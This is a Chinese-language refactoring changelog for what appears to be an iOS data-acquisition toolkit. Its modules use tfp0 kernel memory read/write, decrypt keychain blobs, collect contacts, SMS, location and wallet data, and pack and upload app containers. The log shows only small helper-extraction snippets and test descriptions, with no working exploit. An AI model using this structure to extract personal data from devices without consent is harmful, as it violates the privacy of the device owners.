> 新增 `tests/test_keychain_fixed_blob_assign.py`（68 断言：helper 签名 8 参逐项 / 体内 7 行逐行一致 / void 无 return / 无分支；位置序 `ParseFixedBlobLayout < helper < aes_key_unwrap`；两调用点在 `DecryptBlobV5Plus` 体内各 1 处（缩进 16 / 8）且旧 7 行在调用点清零；7 项计数基线与当前双对拍（基线 `cef3124` = 第 80 轮）+ `ParseFixedBlobLayout(` 与 `BlobFixedLayout fixed;` 保留 + 行数 725 → 732；文本重建等价（删 helper 块 + 2 处调用换回基线旧 7 行后与基线全文逐字相等）；Linux g++ 探针：抽 `struct BlobFixedLayout` + helper 原文 + 最小 stub，`g++ -std=c++11 -O0` 真编译真跑，覆盖七字段逐一拷贝 / fixed 不被修改 / 第二次调用覆盖旧值，探针以 `keychain_fixed_blob_assign_probe OK` 收尾）。字段语义（逐字段直拷、不校验、不改 `fixed`）与调用时机（v7/8 回退分支内、v5/6 解析成功之后）逐项不变，对外协议输出不变。

> 第 82 轮（实现收口，不改协议输出）：`src/sample/UIOpserSvc.m` 版本尾段比较块收口（1339 → 1340 行；+15 / -14）。
> `+[UIOpserSvc version:inStart:end:]` 两处逐字同形的 6 行版本尾段比较块（`for (NSUInteger j = 0; j < 3; j++) {` / `NSInteger vj = j < v.count ? [v[j] integerValue] : 0;` / `NSInteger ej = j < e.count ? [e[j] integerValue] : 0;` / `if (vj < ej) return YES;` / `if (vj > ej) return NO;` / `}` / `return YES;`，仅缩进不同：12 空格 = `if (vi > si) {` 分支内，4 空格 = 末尾 `version == start` 分支）→ 文件内 `static BOOL DPCompareVersionToEnd(NSArray<NSString*>* v, NSArray<NSString*>* e)`（置于 `#import <stdlib.h>` 之后、`#pragma mark - LKBoundHTTP` 之前；体内同 6 行块 + 尾 `return YES;`）。两处调用点改为 `return DPCompareVersionToEnd(v, e);`（缩进 12 / 4）。
> 计数（剥注释后）：`DPCompareVersionToEnd(` 0 → 3（1 定义 + 2 调用）、`return DPCompareVersionToEnd(v, e);` 0 → 2、`for (NSUInteger j = 0; j < 3; j++) {` 2 → 1、`NSInteger vj = ...` 2 → 1、`NSInteger ej = ...` 2 → 1、`if (vj < ej) return YES;` 2 → 1、`if (vj > ej) return NO;` 2 → 1、`return YES;` 18 → 16、`return NO;` 37 → 36；未动面：外层 `for (NSUInteger i = 0; i < 3; i++) {` / `NSInteger vi`·`si`·`ei` 各 1、`if (vi < si) return NO;` 1、`if (vi > si) {` 1、`componentsSeparatedByString:@"."` 3、`if (version.length == 0 || ...) return NO;` 1、两处注释（`// 已 > start，再比 end`、`// version == start：还需满足 <= end`）。
> 新增 `tests/test_uiopser_version_compare.py`（78 断言：helper 签名两参 / 体内 6 行逐行一致 / 3 个 return（YES×2、NO×1）/ 无副作用；位置序 `#import <stdlib.h> < helper < #pragma mark - LKBoundHTTP < version:inStart:end:`；两调用点在方法体内各 1 处（缩进 12 / 4，行级锚定）且旧 6 行关键字清零、外层 for i 与 `if (vi > si) {` 及两条注释保留、调用顺序 12 缩进在 `if (vi > si) {` 之后、4 缩进在 `version == start` 注释之后；18 项计数基线与当前双对拍（基线 `0c1e779` = 第 81 轮）+ 行数 1339 → 1340；文本重建等价（删 helper 块 + 两处调用换回基线旧 6 行（内部行 +4 缩进）后与基线全文逐字相等）；Linux g++ 探针：抽 helper 原文 + 机械映射成 C++（NArray/NSString stub，`[v[j] integerValue]` → `v[j].integerValue()`），`g++ -std=c++11 -O0` 真编译真跑，覆盖 10 个用例（15.0<26.0 / 26.0>15.0 / 相等 / 第三段差异 / 短数组补 0 双向 / 空数组），探针以 `uiopser_version_compare_probe OK` 收尾）。比较语义（逐段前 3 段、缺位补 0、v<e→YES、v>e→NO、全等→YES）与调用时机逐项不变，对外行为（版本区间判定）不变。

> 第 83 轮（实现收口，不改协议输出）：`src/alert/GrantAlert.m` showAlert / showActionSheet 调起块收口（222 → 227 行；+23 / -18）。
> `+ (instancetype)showAlertInViewController:...` 与 `+ (instancetype)showActionSheetInViewController:...` 两处逐字同形的 9 行 `return [self showInViewController:vc ...]` 调起块（`withTitle:title` / `message:message` / `preferredStyle:UIAlertControllerStyle{Alert|ActionSheet}` / `cancelButtonTitle:cancelButtonTitle` / `destructiveButtonTitle:destructiveButtonTitle` / `otherButtonTitles:otherButtonTitles` / `popoverPresentationControllerBlock:nil` / `tapBlock:tapBlock];`，唯一差异为 preferredStyle 常量）→ 文件内 `static GrantViewController* GrantShowStyled(Class cls, UIViewController* vc, NSString* title, NSString* message, UIAlertControllerStyle style, NSString* cancelButtonTitle, NSString* destructiveButtonTitle, NSArray* otherButtonTitles, void (^tapBlock)(UIAlertAction*, NSInteger))`（置于 `@interface GrantViewController ()` 的 `@end` 之后、`@implementation GrantViewController` 之前；体内 9 行逐参数透传，cls 传 self 保持类方法多态语义）。两处调用点改为 2 行 `return GrantShowStyled(self, vc, title, message, UIAlertControllerStyleAlert,` + 续行 `cancelButtonTitle, destructiveButtonTitle, otherButtonTitles, tapBlock);`（另一处 ActionSheet 同理）。
> 计数（剥注释后）：`return [self showInViewController:vc` 2 → 0、`withTitle:title` 2 → 1、`message:message` 3 → 2、`preferredStyle:UIAlertControllerStyleAlert` 1 → 0、`preferredStyle:UIAlertControllerStyleActionSheet` 1 → 0、`popoverPresentationControllerBlock:nil` 2 → 1、`tapBlock:tapBlock];` 3 → 2、`GrantShowStyled(` 0 → 3（1 定义 + 2 调用）、`return GrantShowStyled(self` 0 → 2、`[cls showInViewController:vc` 0 → 1；未动面：`controllerWithTitle:...` / `controllerWithConfig:`（`UIAlertControllerStyle st = config.preferredStyle == 0 ? ...` 与 cancel/destructive/other 三类 UIAlertAction 构造）、`showInViewController:...`（`alertRootVC` / `UIWindow` / `makeKeyAndVisible` / present 完成块）、`present:` / `viewWillAppear:` / `viewWillDisappear:` / `viewDidDisappear:` / `visible` / `cancelButtonIndex` / `firstOtherButtonIndex` / `destructiveButtonIndex` / `alertConfig` getter/setter、`+ (instancetype)showInViewController:` 方法签名与签名收尾行。
> 新增 `tests/test_grantalert_show_styled.py`（100 断言：helper 签名 9 参逐项 / 体内 9 行逐行一致 / 恰 1 个 return / 无 if·for / 体内无 self 与 style 常量；位置序 `@interface GrantViewController () < helper < @implementation < +showInViewController: < +showAlertInViewController: < +showActionSheetInViewController:`；两调用点方法体各剩 2 行且行级锚定（缩进 4 / 续行 27）、旧 9 行清零；16 项计数基线与当前双对拍（基线 `4b63e0c` = 第 82 轮）+ 行数 222 → 227；文本重建等价（删 helper 段 + 两处调用换回基线旧 9 行后与基线全文逐字相等）；Linux g++ 探针：抽 helper 原文做 ObjC→C++ 机械映射（Class→C* / NSString*→const char* / UIAlertControllerStyle→int / block→函数指针 / 消息发送→方法调用），`g++ -std=c++11 -O0` 真编译真跑，覆盖 alert 与 actionSheet 两种 style、参数逐项透传、返回值 == cls、popover 恒为 nullptr、tapBlock 透传后可调用、三次调用互不干扰，探针以 `grantalert_show_styled_probe OK` 收尾）。方法体剩余语义（调 `showInViewController:vc` 的 9 个实参、nil 的 popover、tapBlock 直传）逐项不变，对外 UI 呈现行为不变。

> 第 84 轮（实现收口，不改协议输出）：`src/sample/PartialZip.m` 本地文件头读取块收口（533 → 542 行；+15 / -6）。
> `- (id)_fetchFileHeader:` 与 `- (id)_fetchCompressedFile:error:` 两处逐字同形的 4 行本地文件头读取块（`if (!local) return nil;` / `zip_local_file_header lh;` / `memcpy(&lh, local.bytes, sizeof(lh));` / `if (lh.signature != ZIP_LOCAL_FILE_HEADER_SIG) {`）→ 文件内 `static int LPReadLocalHeader(NSData* local, zip_local_file_header* out)`（置于 `zip_local_file_header` typedef 之后、`@interface Partial ()` 之前；体内 3 行：`if (!local) return 0;` / `memcpy(out, local.bytes, sizeof(*out));` / `return out->signature == ZIP_LOCAL_FILE_HEADER_SIG ? 1 : -1;`；返回值 1 = 签名有效 / 0 = local 为空 / -1 = 签名非法）。两处调用点改为 4 行 `zip_local_file_header lh;` + `int lhr = LPReadLocalHeader(local, &lh);` + `if (lhr == 0) return nil;` + `if (lhr < 0) {`，两处错误处理体逐字保留（前者 `NSLog` + `return nil`；后者 `NSString* msg = [NSString stringWithFormat:...]` + `NSLog(@"%@", msg)` + `if (error) *error = LPErr(13, msg);` + `return nil`）。
> 计数（剥注释后）：`if (!local) return nil;` 2 → 0、`memcpy(&lh, local.bytes, sizeof(lh));` 2 → 0、`if (lh.signature != ZIP_LOCAL_FILE_HEADER_SIG) {` 2 → 0、`zip_local_file_header lh;` 2 → 2（两处调用点保留）、`LPReadLocalHeader(` 0 → 3（1 定义 + 2 调用）、`int lhr = LPReadLocalHeader(local, &lh);` 0 → 2、`if (lhr == 0) return nil;` 0 → 2、`if (lhr < 0) {` 0 → 2、`local.bytes` 2 → 1、`lh.signature` 4 → 2、`ZIP_LOCAL_FILE_HEADER_SIG` 5 → 4、`Local file header signature is invalid!` 2 → 2、`_getBytesInRange:NSMakeRange(header->localHeaderOffset, 30)` 2 → 2、`valueWithBytes:&lh objCType:@encode(zip_local_file_header)` 1 → 1、`LPErr(13, msg)` 1 → 1；未动面：`_getBytesInRange:` 两次取 30 字节、`_fetchFileHeader:` 的 `if (!header) return nil;` 与 `NSValue valueWithBytes:objCType:` 返回、`_fetchCompressedFile:error:` 的 nil header / `flags & 0x0001` 加密 / `flags & 0x0008` data descriptor 三个早退与 `dataOff` / `compSize` 计算、`_processZip64:adjustedFields:`、`_decompressFile:fileHeader:error:` 等其余 Partial 方法。
> 新增 `tests/test_partialzip_local_header.py`（89 断言：helper 签名 2 参 / 体内 3 行逐行一致 / 恰 2 个 return / 恰 1 处 if / 无 `return nil` / 含 SIG 宏；位置序 `zip_local_file_header typedef < helper < @interface Partial () < @implementation Partial < _fetchFileHeader: < _fetchCompressedFile:`；两调用点 4 行新块各 1 处且行级锚定、旧 3 行清零、4 行顺序 lh 声明 < 调用 < lhr==0 < lhr<0、两处错误处理体与早退逐字保留；18 项计数基线与当前双对拍（基线 `1b3aab0` = 第 83 轮）+ 行数 533 → 542；文本重建等价（删 helper 段 + 两处新 4 行块换回基线旧 4 行后与基线全文逐字相等）；Linux g++ 探针：抽 helper 原文映射成 C++（`NSData*`→`Data*`，`local.bytes`→`local->bytes`）+ `zip_local_file_header` / `ZIP_LOCAL_FILE_HEADER_SIG` 定义，`g++ -std=c++11 -O0` 真编译真跑，覆盖 `local==nullptr` 返回 0 且 `out` 不被写（哨兵校验）、有效签名返回 1 且 30 字节逐字段拷贝（versionNeeded/flags/compressionMethod/lastModTime/lastModDate/crc32/compressedSize/uncompressedSize/fileNameLength/extraFieldLength）、签名错返回 -1 且 `out` 已拷贝（错误处理体可读 `lh.signature`）、三次调用覆盖 `out`，探针以 `partialzip_local_header_probe OK` 收尾）。解析语义（local 为空→nil、memcpy 30 字节、签名比较、错误处理分支）与调用时机逐项不变，对外行为（远程 ZIP 本地头解析）不变。

> 第 85 轮（实现收口，不改协议输出）：`src/kernel/RealDeviceKernelMemory.cpp` kr 失败分支收口（77 → 78 行；+9 / -8）。
> `RealDeviceKernelMemory::ReadUnsafe` 与 `RealDeviceKernelMemory::WriteUnsafe` 两处逐字同形的 3 行 kr 失败分支（`if (kr != KERN_SUCCESS) {` / `return -1;` / `}`，其后分别 `return (ssize_t)out_size;` / `return (ssize_t)len;`）→ namespace kernel 内 `static ssize_t KRResult(kern_return_t kr, ssize_t ok)`（置于 `namespace kernel {` 之后、构造函数之前；体内 1 行三目 `return kr == KERN_SUCCESS ? ok : (ssize_t)-1;`）。两处调用点改为 `return KRResult(kr, (ssize_t)out_size);` / `return KRResult(kr, (ssize_t)len);`。
> 计数（剥注释后）：`if (kr != KERN_SUCCESS) {` 2 → 0、`return -1;` 6 → 4（入口早退 2 + `Read`/`Write` 的 `CanRead`/`CanWrite` 早退 2）、`KRResult(` 0 → 3（1 定义 + 2 调用）、`return KRResult(kr, (ssize_t)out_size);` 0 → 1、`return KRResult(kr, (ssize_t)len);` 0 → 1、`return kr == KERN_SUCCESS ? ok : (ssize_t)-1;` 0 → 1、`static ssize_t KRResult(kern_return_t kr, ssize_t ok) {` 0 → 1、`kern_return_t kr = mach_vm_read_overwrite(` 1 → 1、`kern_return_t kr = mach_vm_write(` 1 → 1、`if (tfp0_ == MACH_PORT_NULL || buf == nullptr || len == 0) return -1;` 2 → 2、`(ssize_t)out_size` 1 → 1、`(ssize_t)len` 1 → 1、`if (!CanRead(addr)) return -1;` 1 → 1、`if (!CanWrite(addr)) return -1;` 1 → 1；未动面：`Read`/`Write` 的 `CanRead`/`CanWrite` 早退与转调、两处 `tfp0_ == MACH_PORT_NULL || buf == nullptr || len == 0` 入口早退、`mach_vm_read_overwrite` 五入参（含 `&out_size`）与 `mach_vm_write` 四入参、`CanRead` 的 `addr == 0` / `addr < 0x100000000ULL` 两个低地址判、`CanWrite` 转调 `CanRead`、构造函数与析构函数（不关闭 tfp0）。
> 新增 `tests/test_realkmem_kr_result.py`（79 断言：helper 签名 `static ssize_t KRResult(kern_return_t kr, ssize_t ok)` / 体内 1 行三目逐字一致 / 恰 1 个 return / 无 if / `(ssize_t)-1` 失败值 / 是 file-local static；位置序 `namespace kernel { < helper < 构造函数 < ReadUnsafe < WriteUnsafe < CanRead < CanWrite`；两调用点行级锚定（缩进 4 的整行 `return KRResult(kr, ...);`）、旧 3 行清零（`if (kr != KERN_SUCCESS) {` 0 次）、体内 `return -1;` 只剩入口早退 1 个、mach_vm 调用与入参早退保留、顺序 入口早退 < mach_vm 调用 < KRResult 调用；18 项计数基线与当前双对拍（基线 `9193234` = 第 84 轮）+ 行数 77 → 78；文本重建等价（删 helper 段 + 两处调用换回基线旧 4 行后与基线全文逐字相等）；Linux g++ 探针：抽 helper 原文 + `kern_return_t` / `KERN_SUCCESS` / `ssize_t` stub，`g++ -std=c++11 -O0` 真编译真跑，覆盖 8 个用例（kr=0 透传 ok 0/1/4096/-7；kr=1/5/14/-1 → -1），探针以 `realkmem_kr_result_probe OK` 收尾）。`kr` 失败返回 -1、成功透传字节数的语义逐项不变，tfp0 读写行为不变。

> 第 86 轮（实现收口，不改协议输出）：`src/kernel/CustomRWRealDeviceKernelMemory.cpp` 回调校验转发块收口（104 → 112 行；+9 / -1）。
> `CustomRWRealDeviceKernelMemory::ReadUnsafe` 与 `WriteUnsafe` 两处逐字同形的 2 行回调校验+转发块（`if (!read_fn_ || !buf || len == 0) return -1;` / `return read_fn_(addr, buf, len);`，Write 侧仅 `read_fn_`→`write_fn_`、`void*`→`const void*`）→ namespace kernel 内模板函数 `template <typename Fn, typename Buf>` + `static ssize_t CRWDispatch(const Fn& fn, uint64_t addr, Buf buf, size_t len)`（置于 `namespace kernel {` 之后、构造函数之前；体内 2 行：`if (!fn || !buf || len == 0) return -1;` / `return fn(addr, buf, len);`）。两处调用点改为 `return CRWDispatch(read_fn_, addr, buf, len);` / `return CRWDispatch(write_fn_, addr, buf, len);`。
> 计数（剥注释后）：`if (!read_fn_ || !buf || len == 0) return -1;` 1 → 0、`if (!write_fn_ || !buf || len == 0) return -1;` 1 → 0、`return read_fn_(addr, buf, len);` 1 → 0、`return write_fn_(addr, buf, len);` 1 → 0、`CRWDispatch(` 0 → 3（1 定义 + 2 调用）、`return -1;` 4 → 3（helper 内 1 + `Read`/`Write` 的 CanRead/CanWrite 早退 2）、`if (!fn || !buf || len == 0) return -1;` 0 → 1、`return fn(addr, buf, len);` 0 → 1、`template <typename Fn, typename Buf>` 0 → 1、`static ssize_t CRWDispatch(` 0 → 1、`return CRWDispatch(read_fn_, addr, buf, len);` 0 → 1、`return CRWDispatch(write_fn_, addr, buf, len);` 0 → 1、`read_fn_` 3 → 2（构造函数初始化 + 调用点）、`write_fn_` 3 → 2、`len == 0` 2 → 1、`if (!CanRead(addr)) return -1;` 1 → 1、`if (!CanWrite(addr)) return -1;` 1 → 1、`return ReadUnsafe(addr, buf, len);` 1 → 1、`return WriteUnsafe(addr, buf, len);` 1 → 1；未动面：`Read`/`Write` 的 CanRead/CanWrite 早退与转调、`CanRead` 的 `addr == 0` / `addr < 0x100000000ULL` 两个低地址判、`CanWrite` 转调 `CanRead`、`KallocDataAlloc`（mach_port_allocate 失败 printf + return 0、`size <= 0x80` 返回 `(uint64_t)port`、mach_vm_allocate 回退与 mach_port_destroy、两处提示 printf）、`KmemAllocMultiple`（null 早退 + memset + 逐项统计 printf）、构造函数与析构函数。
> 新增 `tests/test_customrw_dispatch.py`（79 断言：helper 形态 `template <typename Fn, typename Buf>` 紧邻定义 / `static ssize_t CRWDispatch(const Fn& fn, uint64_t addr, Buf buf, size_t len)` / 体内 2 行逐行一致 / 恰 2 个 return / 恰 1 处 if / `!fn` `!buf` `len == 0` `fn(addr, buf, len)` / file-local static；位置序 `namespace kernel { < helper < 构造函数 < Read < Write < ReadUnsafe < WriteUnsafe < CanRead < CanWrite < KallocDataAlloc < KmemAllocMultiple`；两调用点方法体各只剩 1 行且行级锚定（缩进 4）、体内无 if 无 `return -1`、传 `read_fn_`/`write_fn_`；20 项计数基线与当前双对拍（基线 `3b929e2` = 第 85 轮）+ 行数 104 → 112；文本重建等价（删 helper 注释+定义 + 两处调用换回基线旧 2 行后与基线全文逐字相等）；Linux g++ 探针：抽 helper 原文 + `std::function` 读写回调实参，`g++ -std=c++11 -O0` 真编译真跑，覆盖 read 正常（透传 len + 回调 1 次 + 写入 buf）/ 空回调 → -1 且不调用 / 空 buf → -1 / len==0 → -1、write 正常 / 空回调 / 空 buf / len==0、回调返回 -1 / 0 / 4096 透传，探针以 `customrw_dispatch_probe OK` 收尾）。回调校验与转发语义逐项不变，对外行为（自定义读写函数经内核内存接口转发）不变。

> 第 87 轮（实现收口，不改协议输出）：`src/acquisition/DataCollector.cpp` prepare 失败分支收口（448 → 455 行；+13 / -6）。
> `SqliteToXml`（原 116-120）与 `CollectContacts`（原 236-240）两处逐字同形的 3 行 prepare 失败分支（`res.error = std::string("prepare failed: ") + sqlite3_errmsg(db);` / `sqlite3_close(db);` / `return res;`）→ namespace acquisition 内 `static CollectionResult APPrepareFailed(CollectionResult& res, sqlite3* db)`（置于 `ColumnText` 之后、「通用 SQL 采集」注释之前；体内 3 行：`res.error = std::string("prepare failed: ") + sqlite3_errmsg(db);` / `sqlite3_close(db);` / `return res;`；引用入参保留 res 已设字段，按值返回）。两处调用点改为 `return APPrepareFailed(res, db);`（缩进 8 的 SqliteToXml 与缩进 12 的 CollectContacts fallback 内层）。
> 计数（剥注释后）：`res.error = std::string("prepare failed: ") + sqlite3_errmsg(db);` 2 → 1（仅 helper 内）、`sqlite3_close(db);` 6 → 5、`return APPrepareFailed(res, db);` 0 → 2、`APPrepareFailed(` 0 → 3（1 定义 + 2 调用）、`static CollectionResult APPrepareFailed(CollectionResult& res, sqlite3* db) {` 0 → 1、`return res;` 12 → 11、`sqlite3_prepare_v2(` 3 → 3、`res.format = "xml";` 1 → 1、`res.format = "vcf";` 1 → 1、`res.format = "json";` 2 → 2、`if (db) sqlite3_close(db);` 2 → 2、`sqlite3_finalize(st);` 2 → 2、`const char* sql2 = "SELECT ROWID, First, Last FROM ABPerson ORDER BY ROWID";` 1 → 1、`if (sqlite3_prepare_v2(db, sql2, -1, &st, nullptr) != SQLITE_OK) {` 1 → 1、`if (sqlite3_prepare_v2(db, sql, -1, &st, nullptr) != SQLITE_OK) {` 2 → 2、`res.error = std::string("db not found: ")` 2 → 2、`"sqlite open failed"` 1 → 1、`std::ostringstream xml;` 1 → 1、`std::ostringstream vcf;` 1 → 1；未动面：`FileSizeOf` / `TimeToStr` / `ColumnText` / `VcfEscape` / `XmlEscape` / `JsonEscape`、`db not found` 与 `sqlite open failed` 两处早退、`sqlite3_prepare_v2` 首次调用与 sql2 回退结构（`// 回退: 最简结构`）、正常路径的 `sqlite3_finalize(st);` + `sqlite3_close(db);`、`CollectContacts` 的 VCF 拼行循环与 `X-ROWID` / `FN:` / `N:` / `TEL;TYPE=CELL:` / `EMAIL:` 字段、`CollectMemo` / `CollectSMS` / `CollectLocation` / `CollectWallet` 其余采集方法。
> 新增 `tests/test_datacollector_prepare_failed.py`（89 断言：helper 签名 `static CollectionResult APPrepareFailed(CollectionResult& res, sqlite3* db)` / 体内 3 行逐行一致 / 恰 1 个 return / 无 if / 含 `sqlite3_errmsg(db)` 与 `sqlite3_close(db);` 与 `"prepare failed: "` 前缀 / 入参 `CollectionResult& res` 引用 / file-local static；位置序 `namespace acquisition { < ColumnText < helper < 「通用 SQL 采集」注释 < SqliteToXml < CollectContacts`；两调用点 `return APPrepareFailed(res, db);` 行级锚定（缩进 8 / 12）、SqliteToXml 与 CollectContacts 体内各恰 1 处、旧 8 缩进与 12 缩进 3 行块清零、保留段（sql2 回退串 / `// 回退: 最简结构` / 首次 prepare 判 / `sqlite3_finalize(st);` / `res.format = "xml"|"vcf";`）逐项在、两函数内正常路径独立行 `sqlite3_close(db);` 各 1 处且保留 `if (db) sqlite3_close(db);`；22 项计数基线与当前双对拍（基线 `fa24f57` = 第 86 轮）+ 行数 448 → 455；文本重建等价（删 helper 注释+定义 + 两处调用换回基线旧 3 行后与基线全文逐字相等）；Linux g++ 探针：抽 helper 原文 + `CollectionResult` 结构 / `sqlite3` stub（`sqlite3_errmsg` / `sqlite3_close` 带调用计数与末次参数记录），`g++ -std=c++11 -O0` 真编译真跑，覆盖 error 拼接、res 已设字段（ok / format / content / records）保留、`sqlite3_close` 恰调 1 次且参数 == &db、入参 res.error 写入（引用语义）、第二次调用（errmsg 变化 + 另一 db + 空字段）互不干扰、第一次返回值不被第二次影响，探针以 `datacollector_prepare_failed_probe OK` 收尾）。prepare 失败时错误串、关库时机与返回的 res 内容逐项不变，对外采集行为不变。

> 第 88 轮（实现收口，不改协议输出）：`src/sample/CacheSync.m` packContainer 内 NSError 构造块收口（363 → 362 行；+8 / -9）。
> `- (BOOL)packContainer:bundle:outPath:error:` 内 3 处逐字同形的 4 行 NSError 构造块（`if (error) *error = [NSError errorWithDomain:kCacheSyncErrorDomain` / `code:CacheSyncErrorFail` / `userInfo:@{@"reason": @"<reason>"}];` / `return NO;`，唯一差异为 reason 字面量 `@"container not readable"` / `@"zip empty"` / `@"write failed"`）→ 文件内 `static BOOL CacheSyncFail(NSError** error, NSString* reason)`（置于 `AppendBE16` 之后、「// 格式: "----WExt"」注释之前；体内 4 行：`if (error) *error = [NSError errorWithDomain:kCacheSyncErrorDomain` / `code:CacheSyncErrorFail` / `userInfo:@{@"reason": reason}];` / `return NO;`；对 error 判空后写回 `*error`，返回 NO）。
> 三处调用点改为 `return CacheSyncFail(error, @"container not readable");` / `return CacheSyncFail(error, @"zip empty");` / `return CacheSyncFail(error, @"write failed");`（缩进 8）。
> 计数（剥注释后）：`[NSError errorWithDomain:kCacheSyncErrorDomain` 4 → 2、`code:CacheSyncErrorFail` 4 → 2、`userInfo:@{@"reason": ` 4 → 2、`if (error) *error = [NSError errorWithDomain:kCacheSyncErrorDomain` 3 → 1（仅 helper 内）、`if (error) *error = ` 3 → 1、`return NO;` 12 → 10、`return CacheSyncFail(` 0 → 3、`CacheSyncFail(` 0 → 4（1 定义 + 3 调用）、`static BOOL CacheSyncFail(NSError** error, NSString* reason) {` 0 → 1、`@"reason": reason` 0 → 1、`if (completion) completion(nil, [NSError errorWithDomain:kCacheSyncErrorDomain` 1 → 1、`@"container not readable"` 1 → 1、`@"zip empty"` 1 → 1、`@"write failed"` 1 → 1、`@"zip empty or missing"` 1 → 1、`kMaxZip` 2 → 2、`"----WExt"` 1 → 1、`AppendBE32(` 6 → 6、`AppendBE16(` 3 → 3、`sqlite3_prepare_v2(` 3 → 3、`sqlite3_close(` 2 → 2、`sqlite3_finalize(` 3 → 3、`shouldIncludeCachePath` 2 → 2、`kSkipBundleTokens` 5 → 5、`kCacheSubpaths` 4 → 4、`NSLog(@"` 3 → 3、`packContainer:` 1 → 1、`uploadPackedFile:` 1 → 1、`sha256Hex` 2 → 2、`openStoreAtPath:` 1 → 1、`closeStore` 2 → 2、`return YES;` 6 → 6、`error:(NSError**)error` 1 → 1；未动面：`uploadPackedFile:baseURL:bundleID:chunkSize:completion:` 的 completion 回调路径 NSError 构造（`if (completion) completion(nil, [NSError ...])`，形态不同）、`@interface CacheSync ()` 属性、`scanInstalledAppsWithContainersRoot:` / `shouldSkipBundle:` / `shouldIncludeCachePath:` 过滤、WExt 容器格式头（`"----WExt"` + count:be32 + tocOffset:be32 + 记录流 + TOC）、`sha256Hex:`、SQLite KV 四方法（`openStoreAtPath:` / `closeStore` / `dataForKey:` / `setData:forKey:` / `allEntries`）。
> 新增 `tests/test_cachesync_fail_helper.py`（126 断言：helper 签名 `static BOOL CacheSyncFail(NSError** error, NSString* reason)` / 体内 4 行逐行一致 / 恰 1 个 return / 恰 1 个 if / `if (error)` 判空写回 `*error = [NSError` / 含 `kCacheSyncErrorDomain` 与 `CacheSyncErrorFail` 与 `@"reason": reason` / 不硬编码三处 reason 字面量 / file-local static；位置序 `AppendBE32 < AppendBE16 < helper < 「// 格式: \"----WExt\"」< packContainer: < uploadPackedFile: < sha256Hex: < openStoreAtPath:`；三调用点行级锚定（缩进 8，逐字 `        return CacheSyncFail(error, @"...");`）、顺序为 container < zip empty < write failed、packContainer: 内旧 4 行块清零、保留段（NSFileManager 早退判 / kMaxZip 常量 / `[out writeToFile:outPath atomically:YES]` / `NSLog(@"[CacheSync] packed` / `return YES;`）、uploadPackedFile: 体内不含 CacheSyncFail 且 completion 版本与 `@"zip empty or missing"` 逐字保留；33 项计数基线与当前双对拍（基线 `e84fc08` = 第 87 轮）+ 行数 363 → 362；文本重建等价（删 helper 注释+定义 + 三处调用换回基线旧 4 行块后与基线全文逐字相等）；Linux g++ 探针：抽 helper 原文映射成 C++（`BOOL`→`bool` / `NSString*`→`const char*` / `[NSError errorWithDomain:...]` 三行 → `MakeNSError(...)` stub），`g++ -std=c++11 -O0` 真编译真跑，覆盖 error 非空写回三字段（domain `CacheSyncErrorDomain` / code 1 / reason 透传）、error == nullptr 不崩不构造且仍返回 false、覆盖已存在的 `*error` 指针且旧对象不被改写、三种 reason 全量回传、同一 error 槽二次调用指针替换、返回值恒 false，探针以 `cachesync_fail_probe OK` 收尾）。packContainer 失败时错误域 / 错误码 / reason 文本 / 是否写 error 与返回 NO 的行为逐项不变，容器打包输出不变。

> 第 89 轮（实现收口，不改协议输出）：`src/mcm/MCMLease.m` 两处 classDir switch 收口（167 → 168 行；+17 / -16）。
> `- (instancetype)initWithClass:identifier:group:part:flags:`（原行 23-30，6 分支含 Temporary / Cache）与 `- (NSArray<NSString*>*)enumerateIdentifiersForClass:`（原行 117-122，4 分支，Temporary / Cache 走 default）两处 classDir switch（前 3 个 case 逐字同形）→ 文件内 `static NSString* MCMClassDirForClass(MCMContainerClass cls, BOOL extended)`（置于 `#import <Foundation/Foundation.h>` 之后、`@implementation MCMLease` 之前；体内 `switch (cls)` 5 case + `default: break;`：Application→`@"Application"` / Data→`@"Data/Application"` / Group→`@"Data/Group"` 三个固定分支；`MCMContainerClassTemporary` 与 `MCMContainerClassCache` 在 `if (extended)` 时分别返 `@"Data/Temporary"` / `@"Data/Caches"` 后 break；末尾 `return @"Data";` 兜底）。
> 两处调用点改为 `NSString* classDir = MCMClassDirForClass(cls, YES);`（缩进 8，initWithClass:，extended=YES 保持原 6 分支语义）与 `NSString* classDir = MCMClassDirForClass(cls, NO);`（缩进 4，enumerateIdentifiersForClass:，extended=NO 时 Temporary / Cache 回落 `@"Data"`，保持原 4 分支 default 语义）。
> 计数（剥注释后）：`switch (cls) {` 2 → 1、`case MCMContainerClassApplication: classDir = @"Application"; break;` 2 → 0、`case MCMContainerClassData: classDir = @"Data/Application"; break;` 2 → 0、`case MCMContainerClassGroup: classDir = @"Data/Group"; break;` 2 → 0、`case MCMContainerClassTemporary: classDir = @"Data/Temporary"; break;` 1 → 0、`case MCMContainerClassCache: classDir = @"Data/Caches"; break;` 1 → 0、`default: classDir = @"Data"; break;` 2 → 0、`NSString* classDir;` 2 → 0、`NSString* classDir = MCMClassDirForClass(cls, YES);` 0 → 1、`NSString* classDir = MCMClassDirForClass(cls, NO);` 0 → 1、`MCMClassDirForClass(` 0 → 3（1 定义 + 2 调用）、`static NSString* MCMClassDirForClass(MCMContainerClass cls, BOOL extended) {` 0 → 1、`case MCMContainerClassApplication: return @"Application";` 0 → 1、`case MCMContainerClassData: return @"Data/Application";` 0 → 1、`case MCMContainerClassGroup: return @"Data/Group";` 0 → 1、`case MCMContainerClassTemporary: if (extended) return @"Data/Temporary"; break;` 0 → 1、`case MCMContainerClassCache: if (extended) return @"Data/Caches"; break;` 0 → 1、`default: break;` 0 → 1、`return @"Data";` 0 → 1、`@"/var/mobile/Containers"` 2 → 2、`leaseForClass:` 3 → 3、`NSLog(@"MCMLease` 2 → 2、`enumerateIdentifiersForClass:` 2 → 2、`enumerateContainersOfClass:` 2 → 2、`MCMFilzaStart` 2 → 2、`MCMEnsureState` 2 → 2、`MCMBridge` 2 → 2、`dispatch_once` 2 → 2、`activate:` 2 → 2、`invalidate` 3 → 3、`case MCMContainerClass` 8 → 5、`default:` 2 → 1；未动面：`leaseForClass:...` 两个类方法（含 `partDomain:` 版本）、`activate:` / `invalidate` / `dealloc` 与 `MCMLease` 的 NSError 构造、`MCMSharedAPI +sharedAPI`（dispatch_once 单例）、`enumerateContainersOfClass:`、`MCMFilzaStart` / `MCMEnsureState` / `MCMBridge` 三个全局函数、include/mcm/MCMLease.h 枚举（MCMContainerClass 1..5 / MCMContainerPart 1..3）与类接口。
